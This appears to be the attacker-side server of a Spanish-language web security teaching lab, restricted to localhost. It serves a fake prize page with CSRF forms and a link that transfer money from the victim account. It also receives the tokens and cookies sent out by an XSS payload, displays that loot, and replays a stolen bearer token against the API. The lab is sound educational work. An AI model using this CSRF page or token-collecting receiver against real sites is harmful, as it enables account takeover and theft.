// La web del atacante, en http://127.0.0.1:4100. Es otro sitio: no comparte
// cookies ni localStorage con la aplicación, y no puede leer sus respuestas.
//
//   /premio   una página con trampa, para el caso 4
//   /robo     recibe lo que le manda el XSS, para el caso 2
//   /botin    enseña lo que ha recibido
//
// Los datos solo se guardan en memoria, en este ordenador.
import express from "express";

const API = "http://localhost:3100/api";
let botin = [];

const escapar = (texto) =>
  String(texto).replace(/[&<>"']/g, (c) => `&#${c.charCodeAt(0)};`);

const pagina = (titulo, cuerpo) => `<!doctype html>
<html lang="es"><meta charset="utf-8"><title>${titulo}</title>
<style>body{font:16px/1.5 system-ui;max-width:46rem;margin:2rem auto;padding:0 1rem;background:#fff5f5}
button{font:inherit;padding:.5rem 1rem}pre{white-space:pre-wrap;overflow-wrap:anywhere;background:#fff;padding:1rem;border:1px solid #ccc}</style>
<h1>${titulo}</h1>${cuerpo}</html>`;

export function arrancarAtacante() {
  const app = express();
  app.use(express.urlencoded({ extended: false }));

  // Caso 4. Tres formas de usar la sesión de Ana sin conocerla.
  // Son formularios y enlaces normales: no hace falta JavaScript, y se podrían
  // enviar solos al abrir la página. Aquí hay que pulsar para verlo con calma.
  app.get("/premio", (req, res) => {
    const formulario = (ruta) => `
      <form method="POST" action="${API}/${ruta}/transferir">
        <input type="hidden" name="para" value="malo">
        <input type="hidden" name="importe" value="100">
        <button>Reclamar premio</button>
      </form>`;
    res.send(
      pagina(
        "¡Te ha tocado un premio!",
        `<p>1. Formulario contra <code>POST /api/mal/transferir</code></p>${formulario("mal")}
         <p>2. Enlace contra <code>GET /api/mal/transferir</code></p>
         <p><a href="${API}/mal/transferir?para=malo&amp;importe=100">Ver premio</a></p>
         <p>3. Formulario contra <code>POST /api/bien/transferir</code></p>${formulario("bien")}
         <p>Después de cada uno, vuelve a la aplicación y mira el saldo de Ana.</p>`
      )
    );
  });

  // Caso 2. Aquí llega lo que envía el onerror del comentario.
  app.get("/robo", (req, res) => {
    const { token, cookies, datos } = req.query;
    botin.push({ token, cookies, datos });
    console.log("ATACANTE: ha llegado un botín. Míralo en http://127.0.0.1:4100/botin");
    res.sendStatus(204);
  });

  app.get("/botin", (req, res) => {
    const filas = botin
      .map((b, i) => {
        const hayToken = b.token && b.token !== "null";
        return `<h2>Robo ${i + 1}</h2>
          <pre>token en localStorage: ${escapar(hayToken ? b.token : "(nada)")}
document.cookie:       ${escapar(b.cookies || "(nada)")}
respuesta de /api/yo:  ${escapar(b.datos)}</pre>
          ${hayToken ? `<form method="POST" action="/usar/${i}"><button>Usar el token desde aquí</button></form>` : ""}`;
      })
      .join("");
    res.send(pagina("Botín", (filas || "<p>Todavía no hay nada.</p>") + `<form method="POST" action="/vaciar"><p><button>Vaciar</button></p></form>`));
  });

  // Con el token, el atacante ya no necesita el navegador de Ana: hace la
  // petición desde su propio programa. CORS no interviene, porque esto es Node.
  app.post("/usar/:i", async (req, res) => {
    const robado = botin[Number(req.params.i)];
    if (!robado) return res.redirect("/botin");
    const respuesta = await fetch(`${API}/yo`, {
      headers: { Authorization: `Bearer ${robado.token}` },
    });
    res.send(
      pagina(
        "Dentro de la cuenta",
        `<pre>GET ${API}/yo  ->  ${respuesta.status}
${escapar(await respuesta.text())}</pre><p><a href="/botin">Volver</a></p>`
      )
    );
  });

  app.post("/vaciar", (req, res) => {
    botin = [];
    res.redirect("/botin");
  });

  // 127.0.0.1: solo se puede abrir desde este ordenador
  app.listen(4100, "127.0.0.1", () =>
    console.log("La web del atacante:  http://127.0.0.1:4100/premio y /botin")
  );
}
